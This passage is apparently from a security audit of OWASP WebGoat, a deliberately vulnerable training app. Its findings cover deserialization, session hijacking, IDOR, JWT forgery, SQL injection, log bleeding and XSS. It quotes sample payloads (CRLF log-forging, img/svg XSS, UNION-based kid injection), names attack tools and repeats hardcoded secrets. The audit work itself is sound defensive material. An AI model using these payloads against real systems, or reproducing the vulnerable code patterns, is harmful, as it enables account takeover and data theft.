- **Explanation**: The `modulus` request parameter is taken verbatim from the attacker-controlled HTTP request and written straight into the application log without any validation or newline stripping. Although SLF4J parameterized logging prevents format-string abuse, it does **not** prevent CRLF injection: an attacker can submit `modulus=<hex>%0d%0a2024-01-01 10:00:00 INFO  ...forged entry...` and the raw CR/LF bytes are emitted into the log file/console. This allows an authenticated attacker to forge arbitrary log lines (spoofing successful logins, other users' actions, or benign-looking entries), hide the real attack traffic, poison SIEM/log-analytics pipelines, or in console-based appenders (e.g., ANSI/terminal-emulating viewers) inject escape sequences. The impact is limited to integrity/availability of the audit trail, so severity is low, but the weakness is concrete and trivially reachable because the value is reflected from an unauthenticated-shape POST parameter with no length or character-set restriction before logging.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Unsafe Deserialization of User-Controlled Data (Remote Code Execution)
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
    @PostMapping("/InsecureDeserialization/task")
    @ResponseBody
    public AttackResult completed(@RequestParam String token) throws IOException {
      String b64token;
      long before;
      long after;
      int delay;

      b64token = token.replace('-', '+').replace('_', '/');

      try (ObjectInputStream ois =
          new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
        before = System.currentTimeMillis();
        Object o = ois.readObject();
```
- **Explanation**: The `token` request parameter is taken verbatim from the HTTP request, only re-padded/URL-decoded, Base64-decoded and then fed directly into `ObjectInputStream.readObject()`. Java deserialization executes attacker-reachable code during object reconstruction: `readObject()` invokes `readResolve()`, `readObject()`/`readExternal()` of the serialized graph, and any class on the classpath can participate in a gadget chain (Commons Collections, Spring/CGLib `MethodInvokeTypeProvider`, `TemplatesImpl` bytecode loading, JDK `AnnotationInvocationHandler`, JDBC row-set providers, etc.). An attacker simply crafts a payload with a tool such as ysoserial (e.g. `CommonsCollections2`/`Spring1`/`Jdk7u21`), Base64-encodes it and posts it to `/InsecureDeserialization/task`, achieving arbitrary code execution in the server JVM with the privileges of the WebGoat process — data theft, writing webshells, pivoting into the internal network. There is no `ObjectInputFilter`/allowlist, no signature or MAC over the token, and no class restriction, so the "wrong type" checks that occur *after* `readObject()` return are useless: the malicious side effects already fired. The `catch (Exception e)` handler even returns a generic failure message, giving the attacker a reliable blind oracle for payload tuning (and the deliberate 3–7 s delay check can be met by a `Thread.sleep`-based DoS gadget). This endpoint must never deserialize untrusted bytes; use a data-only format (JSON with strict DTO binding, signed/encrypted tokens) or, at minimum, JDK serialization filtering with a strict allowlist.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [CRITICAL] Predictable session identifiers enable session hijacking
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25` (see also `:29-32`)
- **CWE**: CWE-330
- **Evidence**:
```java
  private static long id = new Random().nextLong() & Long.MAX_VALUE;
  ...
  private static final Supplier<String> GENERATE_SESSION_ID =
      () -> ++id + "-" + Instant.now().toEpochMilli();
  public static final Supplier<Authentication> AUTHENTICATION_SUPPLIER =
      () -> Authentication.builder().id(GENERATE_SESSION_ID.get()).build();
```
- **Explanation**: Session identifiers are derived from a monotonically increasing counter (`++id`) concatenated with a millisecond timestamp — no cryptographic randomness at all (`java.util.Random` is only used once, for the starting counter value, and is not a CSPRNG; and knowing any two IDs reveals the counter step, which is always 1). An attacker can therefore enumerate or predict the exact session ID issued by `authorizedUserAutoLogin()` (line 57-59) and present it to `authenticate()`, which authenticates the request purely on the basis of `sessions.contains(authentication.getId())` (lines 40-44) with no credential, signature, or user binding. This is a complete authentication bypass / session-hijack primitive: an attacker who knows their own recently issued ID (e.g. `42-1712300000000`) can simply try `43-...`, `44-...` with plausible timestamps and take over another user's authenticated session.

### [HIGH] Session state accepted without any credential verification (identity spoofing via supplied ID)
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:40`
- **CWE**: CWE-287
- **Evidence**:
```java
    if (StringUtils.isNotEmpty(authentication.getId())
        && sessions.contains(authentication.getId())) {
      authentication.setAuthenticated(true);
      return authentication;
    }
```
- **Explanation**: The provider grants `authenticated = true` to any request that merely presents a string found in the session queue. There is no check that the caller owns the session, no MAC/HMAC over the token, no binding to a user identity, and no re-authentication. Combined with the trivially enumerable token format, an unauthenticated remote attacker can authenticate as any previously active session. Because `sessions` is an unbounded-in-time FIFO (only capped at 50 entries) and never expires on a time basis, harvested IDs remain valid for an indefinite window.

### [MEDIUM] Insufficient session expiration / uncontrolled eviction of live sessions
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:63`
- **CWE**: CWE-613
- **Evidence**:
```java
  protected boolean addSession(String sessionId) {
    if (sessions.size() >= MAX_SESSIONS) {
      sessions.remove();
    }
    return sessions.add(sessionId);
  }
```
- **Explanation**: Session identifiers are never invalidated by age, idle timeout, logout, or user change; they live for the lifetime of the application context and are only discarded when the 50-slot FIFO queue overflows. Stolen/guessed IDs therefore stay usable indefinitely, and legitimate sessions are silently destroyed by an attacker simply issuing >50 new authentication requests (a session-denial condition that also forces the victim's traffic through the weak-ID path again).

### [MEDIUM] Non thread-safe collection shared across all requests (application-scoped bean)
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:24`
- **CWE**: CWE-362
- **Evidence**:
```java
@ApplicationScope
@Component
public class HijackSessionAuthenticationProvider implements AuthenticationProvider<Authentication> {

  private Queue<String> sessions = new LinkedList<>();
```
- **Explanation**: A single singleton instance shared by all HTTP request threads mutates a plain `LinkedList` and a static `long id` (`++id`) without any synchronization. Concurrent `addSession`/`contains`/`remove` calls can corrupt the linked list (lost nodes, broken links, infinite loops on older JVMs) and make `id` increments non-atomic, so two concurrent requests can be handed the *same* session identifier. That produces cross-session aliasing — one user's request being served under another user's already-authenticated session ID — i.e. a race-condition-based authentication/session isolation failure.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Broken Access Control (IDOR) — user-controlled `userId` path variable trusted for profile modification
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40`
- **CWE**: CWE-639
- **Evidence**:
```java
  @PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
  @ResponseBody
  public AttackResult completed(
      @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

    String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
    // this is where it starts ... accepting the user submitted ID and assuming it will be the same
    // as the logged in userId and not checking for proper authorization
    // Certain roles can sometimes edit others' profiles, but we shouldn't just assume that and let
    // everyone, right?
    // Except that this is a vulnerable app ... so we will
    UserProfile currentUserProfile = new UserProfile(userId);
```
- **Explanation**: The handler takes the target account identifier straight from the URL (`{userId}`) and builds the profile object from it. The only value read from the session, `authUserId`, is used exclusively to compare against the *request body* field `userSubmittedProfile.getUserId()` — never against the path variable, and there is no ownership/authorization check anywhere in the method. An attacker therefore issues `PUT /IDOR/profile/<victimId>` with an arbitrary body (e.g. `{"userId":"someone-else","color":"red","role":0}`) and the application happily constructs and mutates the profile of `<victimId>` and stores it (`userSessionData.setValue("idor-updated-other-profile", ...)`). Because the identifier is fully enumerable/sequential, any caller can read-modify other users' profiles (horizontal privilege escalation / Insecure Direct Object Reference), and the resulting state is returned in the response `output(...)`, disclosing the victim's profile attributes back to the attacker.

### [HIGH] Mass Assignment — client-supplied `role` accepted and persisted
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:52`
- **CWE**: CWE-915
- **Evidence**:
```java
    if (userSubmittedProfile.getUserId() != null
        && !userSubmittedProfile.getUserId().equals(authUserId)) {
      // let's get this started ...
      currentUserProfile.setColor(userSubmittedProfile.getColor());
      currentUserProfile.setRole(userSubmittedProfile.getRole());
      // we will persist in the session object for now in case we want to refer back or use it later
      userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The authorization/role attribute of the profile is bound directly from the JSON request body and copied onto the server-side profile object that is then persisted, with no allow-listing of writable fields and no check that the caller is permitted to change roles. Any attacker can self-assign the privileged value (`"role": 0`, the value the code treats as admin — see the `getRole() <= 1` success branch on line 59) and have it stored, obtaining the privileges that this role grants elsewhere in the application (vertical privilege escalation). Even where the role is not acted on immediately, persisting an attacker-chosen role into the session/profile object gives the attacker the privileged context on subsequent requests that consume it.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference — missing ownership check on `/IDOR/profile/{userId}`
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-863 (Incorrect Authorization)
- **Evidence**:
```java
  @GetMapping(
      path = "/IDOR/profile/{userId}",
      produces = {"application/json"})
  @ResponseBody
  public AttackResult completed(@PathVariable("userId") String userId) {

    Object obj = userSessionData.getValue("idor-authenticated-as");
    if (obj != null && obj.equals("tom")) {
      // going to use session auth to view this one
      String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
      if (userId != null && !userId.equals(authUserId)) {
        // on the right track
        UserProfile requestedProfile = new UserProfile(userId);
        // secure code would ensure there was a horizontal access control check prior to dishing up
        // the requested profile
        if (requestedProfile.getUserId() != null
            && requestedProfile.getUserId().equals("2342388")) {
          return success(this)
              .feedback("idor.view.profile.success")
              .output(requestedProfile.profileToMap().toString())
              .build();
```
- **Explanation**: The handler takes the record identifier straight from the URL path (`{userId}`) and uses it to load and then return another user's profile data (`requestedProfile.profileToMap().toString()` is echoed back to the caller). The only "checks" performed are (a) the session attribute `idor-authenticated-as` equals `"tom"` and (b) the requested id merely *differs* from the session's own `idor-authenticated-user-id` — condition (b) actually rewards requesting someone else's record. No lookup of the requested profile's owner, no role/ownership/entitlement verification, and no per-user authorization decision is ever made before the profile is serialized into the response. An authenticated attacker can therefore enumerate user ids (e.g. `/WebGoat/IDOR/profile/<id>`) and harvest other users' profile information, i.e. classic horizontal privilege escalation / IDOR with confidentiality impact across the whole user base. The fix is to resolve the requested record from the data store and reject the request unless the record's owner matches the authenticated principal (or the caller holds an explicit privilege for that object), returning an opaque/indirect reference instead of a guessable sequential numeric id.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [CRITICAL] Hardcoded credentials and JWT signing key
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45`
- **CWE**: CWE-798
- **Evidence**:
```java
  public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
  private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: Both the login password and the HMAC signing key for all issued JWTs are compiled into the source (and shipped inside the WAR, where they can also be recovered from the bytecode with `strings`/`javap`). Anyone with the artifact can log in as `Jerry` and, more importantly, forge an arbitrary access token (e.g. `{"user":"Tom","admin":"true"}`) signed with `JWT_PASSWORD`, which `checkout`/`newToken` will accept as fully authentic. The key is also only 16 characters of low-entropy mixed-case text, making it trivially brute-forceable offline for HS512.

### [HIGH] JWT accepted without restricting or verifying the signing algorithm
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:91`
- **CWE**: CWE-347
- **Evidence**:
```java
        Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
        Claims claims = (Claims) jwt.getBody();
        String user = (String) claims.get("user");
        if ("Tom".equals(user)) {
          if ("none".equals(jwt.getHeader().get("alg"))) {
```
- **Explanation**: The parser is created without pinning an allowed algorithm (`require(...)`) and without validating any registered claims. The application then explicitly treats a token whose header carries `alg: none` as a *successful* authentication (`success(...).feedback("jwt-refresh-alg-none")`), i.e. the code path that accepts an unsigned, attacker-controlled token is expected to be reachable. An attacker who can get the parser to accept an unsigned/attacker-chosen-algorithm token can set any `user` claim and pass the `"Tom".equals(user)` access check, and the same pattern at line 121 lets them mint a refreshed session for any user. There is no `exp`, `iss`, `aud` or subject validation either, so any structurally valid token that survives parsing is trusted for authorization.

### [HIGH] Refresh tokens generated with a non-cryptographic PRNG
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:76`
- **CWE**: CWE-330
- **Evidence**:
```java
      String refreshToken = RandomStringUtils.randomAlphabetic(20);
      validRefreshTokens.add(refreshToken);
```
- **Explanation**: `RandomStringUtils.randomAlphabetic` uses `java.util.Random` (a 48-bit Mersenne Twister), not `SecureRandom`. An attacker who observes a few issued refresh tokens (or who can call `/JWT/refresh/login` themselves and collect outputs) can reconstruct the PRNG state and predict tokens handed to other users, then exchange them at `/JWT/refresh/newToken` (line 131) to obtain fresh access tokens for that victim — a full session-hijack primitive.

### [MEDIUM] Expired access tokens accepted, tokens and refresh tokens never expire
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124`
- **CWE**: CWE-613
- **Evidence**:
```java
      } catch (ExpiredJwtException e) {
        user = (String) e.getClaims().get("user");
        refreshToken = (String) json.get("refresh_token");
      }

      if (user == null || refreshToken == null) {
        return ResponseEntity.status(HttpStatus.UNAUTHORIZED).build();
      } else if (validRefreshTokens.contains(refreshToken)) {
        validRefreshTokens.remove(refreshToken);
        return ok(createNewTokens(user));
```
- **Explanation**: `createNewTokens` never calls `setExpiration`, so issued access tokens are valid forever, and refresh tokens are stored in a list with no TTL and are only removed when consumed. The refresh endpoint additionally *deliberately* accepts the claims of an expired token (catching `ExpiredJwtException` and reusing `e.getClaims()`), so the expiration mechanism provides no revocation value at all. A leaked token/refresh pair grants indefinite access, and there is no way to invalidate a session short of restarting the app. The identity used for the new token is taken verbatim from the supplied (expired) token's `user` claim with no binding to the refresh token, so any holder of a refresh token plus any structurally valid token for a victim user is re-issued that victim's session.

### [MEDIUM] Unbounded in-memory refresh token store enables resource exhaustion
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:47`
- **CWE**: CWE-400
- **Evidence**:
```java
  private static final List<String> validRefreshTokens = new ArrayList<>();
```
- **Explanation**: Every successful login appends an entry to a static, never-expiring `ArrayList` that is only pruned on consumption. Unauthenticated callers can hit `/JWT/refresh/login` (or an authenticated user can loop `/JWT/refresh/newToken`) arbitrarily many times, growing this shared list without bound until the JVM runs out of heap; the linear `contains`/`remove` scans also degrade linearly with the number of live tokens, adding a CPU-amplification vector.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [CRITICAL] Hardcoded, low-entropy JWT signing secret enables token forgery (CWE-798)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34`
- **Evidence**:
```java
  public static final String[] SECRETS = {
    "victory", "business", "available", "shipping", "washington"
  };
  public static final String JWT_SECRET =
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HS256 signing key is compiled into the application and is chosen from a hard-coded dictionary of only five single-word secrets (≈5 possibilities, and the whole dictionary is visible in the source/bytecode). An attacker who obtains any token from `/JWT/secret/gettoken` can brute-force the signing key offline (`hashcat`/`jwt_tool` against the 5 candidates, or simply try each) and then forge arbitrary JWS tokens — setting `username: "WebGoat"` and any `Role` — which the endpoint at line 63 will happily accept (`Jwts.parser().setSigningKey(JWT_SECRET)`). This is a complete authentication/authorization bypass and total compromise of every consumer that trusts this key.

### [HIGH] Unauthenticated endpoint issues tokens carrying privileged roles (CWE-862)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:43`
- **Evidence**:
```java
  @RequestMapping(path = "/JWT/secret/gettoken", produces = MediaType.TEXT_HTML_VALUE)
  @ResponseBody
  public String getSecretToken() {
    return Jwts.builder()
        ...
        .claim("Role", new String[] {"Manager", "Project Administrator"})
        .signWith(SignatureAlgorithm.HS256, JWT_SECRET)
        .compact();
  }
```
- **Explanation**: `/JWT/secret/gettoken` has no authentication or authorization requirement and is mapped for *all* HTTP methods (not just GET/POST). Any anonymous caller receives a freshly signed JWT asserting `Role: ["Manager","Project Administrator"]` and `sub: tom@webgoat.org`. Anyone who consumes such tokens downstream is handed administrator-privileged identities to unauthenticated requesters; it also hands the attacker the exact token needed for the offline key cracking described above.

### [MEDIUM] Cryptographically weak PRNG used for key material selection (CWE-338)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:37`
- **Evidence**:
```java
  public static final String JWT_SECRET =
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: `java.util.Random` is a 48-bit linear congruential generator with fully predictable output. Because the secret is derived from PRNG output, an attacker who can observe a small number of tokens/signatures (or the LCG state from other `Random` output in the JVM) can predict which dictionary word is being used and skip the brute force entirely. Security-relevant key selection must use `SecureRandom`, and the key material must not be drawn from a fixed, known list at all.

### [MEDIUM] Verbose exception messages disclosed to the caller (CWE-209)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:76`
- **Evidence**:
```java
    } catch (Exception e) {
      return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
    }
```
- **Explanation**: The raw JJWT parser exception text is echoed back to the unauthenticated requester. jjwt exception messages differentiate between "JWT signature does not match", "The parsed JWT has no sections", "expired JWT", "the parsed JWT's signature algorithm is none", malformed JSON, etc. This gives an attacker an oracle for probing and iterating forged tokens (confirming a guessed key, or discovering which claim/validation failed) and can leak internal library/version details useful for targeting known CVEs. Additionally, line 73 reflects attacker-influenced token content back to the client via `feedbackArgs(user)` without sanitization. Errors should be logged server-side and a generic message returned.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [CRITICAL] Hardcoded JWT signing secret allows token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-321
- **Evidence**:
```java
    public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
... used for both signing and verification:
```java
        String token =
            Jwts.builder()
                .setClaims(claims)
                .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
                .compact();
```
```java
          Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
```
- **Explanation**: The HS512 signing key is a hardcoded, publicly visible constant (`base64("victory")`). Anyone who reads the source (or brute-forces the well-known WebGoat key list) can mint arbitrarily signed HS512 tokens, choosing every claim themselves — `user`, `admin`, `iat`. Every trust decision in this controller (`getVotes`, `vote`, `resetVotes`) rests on this single secret, so signature verification provides no real security: an attacker fully forges identity and privilege, including `admin=true`, and calls the admin-only `POST /JWT/votings` reset endpoint. There is also no key rotation or external secret store.

### [HIGH] Authentication bypass: login issues valid tokens with no credentials and substring user validation
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:110`
- **CWE**: CWE-287
- **Evidence**:
```java
    public void login(@RequestParam("user") String user, HttpServletResponse response) {
      if (validUsers.contains(user)) {
        Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
        claims.put("admin", "false");
        claims.put("user", user);
```
- **Explanation**: `GET /JWT/votings/login?user=<x>` returns a fully signed, server-issued authentication token for any input that is a *substring* of `"TomJerrySylvester"` — no password, no challenge, no session. Because the check is `contains` rather than an equality/lookup against a user set, trivial inputs such as `user=o`, `user=Jerry`, `user=Sylvester` or `user=TomJerry` all succeed, and the same substring logic is reused for authorization in `getVotes` (`!validUsers.contains(user)`) and `vote` (`!validUsers.contains(user)`), so any such string yields a full `UserView` and vote privileges. Any unauthenticated remote attacker obtains credentials in a single request.

### [HIGH] Privilege escalation via client-controlled `admin` JWT claim
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:202`
- **CWE**: CWE-863
- **Evidence**:
```java
          Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
          Claims claims = (Claims) jwt.getBody();
          boolean isAdmin = Boolean.valueOf(String.valueOf(claims.get("admin")));
          if (!isAdmin) {
            return failed(this).feedback("jwt-only-admin").build();
          } else {
            votes.values().forEach(vote -> vote.reset());
```
- **Explanation**: The only authorization check for the privileged `POST /JWT/votings` action is a self-asserted `admin` claim inside the token. Since the signing key is hardcoded (finding #1) and the login endpoint lets anyone request tokens for any valid user, an attacker signs a token with `{"admin":"true","user":"Tom"}`, and `Boolean.valueOf` accepts the string `"true"` — granting full admin state mutation (all vote counters reset). Note also that the login endpoint itself puts the literal string `"false"` in the claim, showing the claim is treated as attacker-influenced data rather than server-authorised state. There is no server-side user/role lookup behind the claim.

### [MEDIUM] Authentication token cookie set without HttpOnly, Secure or SameSite flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004
- **Evidence**:
```java
        Cookie cookie = new Cookie("access_token", token);
        response.addCookie(cookie);
```
- **Explanation**: The JWT is the sole authentication/authorization credential for all endpoints, yet it is emitted as a bare `Set-Cookie` with no `HttpOnly`, `Secure` or `SameSite` attributes. JavaScript running on the page (including any reflected/stored XSS anywhere on the origin) can read `document.cookie` and exfiltrate the token, and the cookie will be transmitted over plain HTTP and attached to cross-site requests, enabling session/token theft and CSRF-style replay of the bearer credential.

### [MEDIUM] JWT tokens never expire — no `exp` claim and no expiration validation
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112`
- **CWE**: CWE-613
- **Evidence**:
```java
        Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
        claims.put("admin", "false");
        claims.put("user", user);
```
```java
          Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
```
- **Explanation**: The token is issued with only an `iat` claim (set 10 days in the future, which jjwt does not validate anyway) and no `exp`/`nbf`. Consequently every parser call (`getVotes`, `vote`, `resetVotes`) accepts the token indefinitely — there is no session timeout and no revocation path. A token captured once (see the cookie finding) or forged offline remains valid forever, and an `iat` in the future additionally breaks any clock-skew sanity logic that might be added later.

### [LOW] Verbose exception details returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:210`
- **CWE**: CWE-209
- **Evidence**:
```java
        } catch (JwtException e) {
          return failed(this).feedback("jwt-invalid-token").output(e.toString()).build();
        }
```
- **Explanation**: Raw jjwt exception strings (which include the parser class, algorithm/key-type and structural details of the rejected token) are echoed into the assignment feedback rendered to the caller. This gives an unauthenticated attacker a token-format oracle useful for crafting a forged token, and can leak internal parser/library information in error responses.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [CRITICAL] SQL Injection via JWT `kid` header (key resolution query)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
  while (rs.next()) {
    return TextCodec.BASE64.decode(rs.getString(1));
  }
```
- **Explanation**: The `kid` (key ID) header is taken verbatim from the attacker-supplied, *unverified* JWT header and concatenated directly into a SQL statement that is executed before any signature check can succeed (the signing key must be resolved in order to verify the token). An attacker can craft a token with an arbitrary `kid` value and break out of the quoted literal, e.g. `' UNION SELECT 'aGVsbG8=' -- ` or `' OR '1'='1`, controlling which secret the resolver returns. Because the attacker both injects the query *and* chooses the returned key material (base64-decoded and used as the HMAC verification key), they can make the server select a known key of their choosing and then sign a forged token (`username: Tom`) that passes verification — full authentication bypass / privilege escalation. Additionally, arbitrary SELECTs (e.g. UNION-based or error-based extraction using `errorMessage[0] = e.getMessage()` which is echoed back to the caller) allow exfiltration of the entire database contents. The fix is to use a `PreparedStatement` with a bound parameter (and to validate/allow-list `kid` values).

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Sensitive credential written to application log (Log Bleeding)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31`
- **CWE**: CWE-532
- **Evidence**:
```java
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The constructor logs the secret admin password at INFO level (and Base64 encoding provides no confidentiality — it is trivially reversible, so it does not mitigate the exposure). Anyone with read access to the application log — e.g. a log-aggregation backend (ELK/Graylog/CloudWatch), a log file served by an Actuator `/logfile` endpoint, a debug log viewer, a crash/heap dump, or an operator/attacker who has gained only read access to log files via a path-traversal or arbitrary-file-read flaw — can recover the exact password and authenticate to `/LogSpoofing/log-bleeding`, bypassing the credential check at line 43. Note also that the value is fixed for the process lifetime, so a single disclosure is permanently valid until restart, and log retention/shipping widens the exposure window considerably. Fix: never write secrets to logs; keep the credential in a protected store or derive it out-of-band, and never encode it merely for "hiding" in log output.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Reflected Cross-Site Scripting via `username` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27`
- **CWE**: CWE-79
- **Evidence**:
```java
    username = username.replace("\n", "<br/>");
    if (username.contains("<p>") || username.contains("<div>")) {
      return failed(this).output("Try to think of something simple ").build();
    }
    if (username.indexOf("<br/>") < username.indexOf("admin")) {
      return success(this).output(username).build();
    }
    return failed(this).output(username).build();
```
- **Explanation**: The `username` request parameter is echoed back inside the `AttackResult` output using only a blocklist that rejects the exact substrings `<p>` and `<div>` (plus a newline→`<br/>` rewrite). Newlines are not required for HTML injection: a payload such as `admin<img src=x onerror=alert(document.cookie)>`, `<svg onload=...>`, or `<script>...</script>` contains no `<p>`/`<div>` and passes every check, so it is returned unescaped in the response body. Because the WebGoat assignment UI injects the assignment output into the DOM (lesson output is rendered as HTML, which is precisely why `<p>`/`<div>`/`<br/>` are contemplated here), the payload executes in the victim's session context. An attacker can deliver the payload through an auto-submitting cross-origin form (POST to `/LogSpoofing/log-spoofing`) or simply trick a user/admin into submitting it, resulting in session cookie/CSRF-token theft, forged assignment submissions, and arbitrary in-app actions with the victim's privileges. The fix is context-aware output encoding (or stripping/rejecting all HTML markup) instead of a two-tag blocklist.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Weak password hashing: single-round SHA‑256 with short, static, predictable salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31`
- **CWE**: CWE-916
- **Evidence**:
```java
  protected String genUserHash(String username, String password, String passwordSalt)
      throws Exception {
    MessageDigest md = MessageDigest.getInstance("SHA-256");
    // salting is good, but static & too predictable ... short too for a salt
    String salted = password + passwordSalt + username;
    // md.update(salted.getBytes("UTF-8")); // Change this to "UTF-16" if needed
    byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
    return Base64.getEncoder().encodeToString(hash);
  }
```
- **Explanation**: `genUserHash()` protects user credentials with one unsalted-in-practice iteration of SHA‑256. SHA‑256 is a fast, purpose-built digest (billions of evaluations/second on a single GPU), not a password KDF, and no work factor, memory cost, or per-user random salt is applied. The salt is supplied by the caller and, as the inline comment admits, is short, static and predictable rather than a unique random value per account, so it defeats neither rainbow tables nor pre-computation. The resulting Base64 hashes are handed to the caller/JSON layer for every user (the object is explicitly built "for admins to view user attributes"), so anyone who can read those hashes — e.g. through the broken access-control path this lesson models, an over-broad listing endpoint, or any datastore/log leak — can recover plaintext passwords offline with a cheap brute-force or a dictionary attack. Additionally, because the salt is shared/static, two users with the same password produce identical hashes, letting an attacker confirm guessed passwords across all accounts from a single guess, and the un-delimited concatenation `password + passwordSalt + username` allows ambiguous/overlapping inputs (e.g. different password/salt splits) to collide into the same digest. Use a purpose-built, tunable KDF such as Argon2id, bcrypt, scrypt or PBKDF2 with a unique high-entropy per-user salt (and unambiguous, length-prefixed encoding of the components).

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [MEDIUM] Hardcoded Cryptographic Salt Constants
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14`
- **CWE**: CWE-321 (also CWE-798 / CWE-760)
- **Evidence**:
```java
  public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
  public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: The password-hashing salts for both the normal user and the privileged/admin flow are fixed, public constants compiled into the application (and visible in the repository/bytecode). Salt values must be unique and secret-derived per credential; with a known, static salt, an attacker who obtains the source (as here) or the deployed jar can precompute rainbow tables / brute-force candidate passwords offline for *every* user of the application, and can deterministically recompute the expected hash of the admin password to forge or replay the credential check performed by the corresponding lesson endpoint. This defeats the purpose of salting and turns any leak of the stored digest into immediate plaintext recovery for privileged accounts. Fix by generating a random per-user salt at registration time (e.g. `SecureRandom`-based) and storing it alongside the digest, using a modern adaptive KDF (BCrypt/Argon2/scrypt/PBKDF2) with a per-user salt rather than a global constant.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [CRITICAL] Missing Function Level Access Control in User Creation (Privilege Escalation)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76`
- **CWE**: CWE-862
- **Evidence**:
```java
  @PostMapping(
      path = {"access-control/users", "access-control/users-admin-fix"},
      consumes = "application/json",
      produces = "application/json")
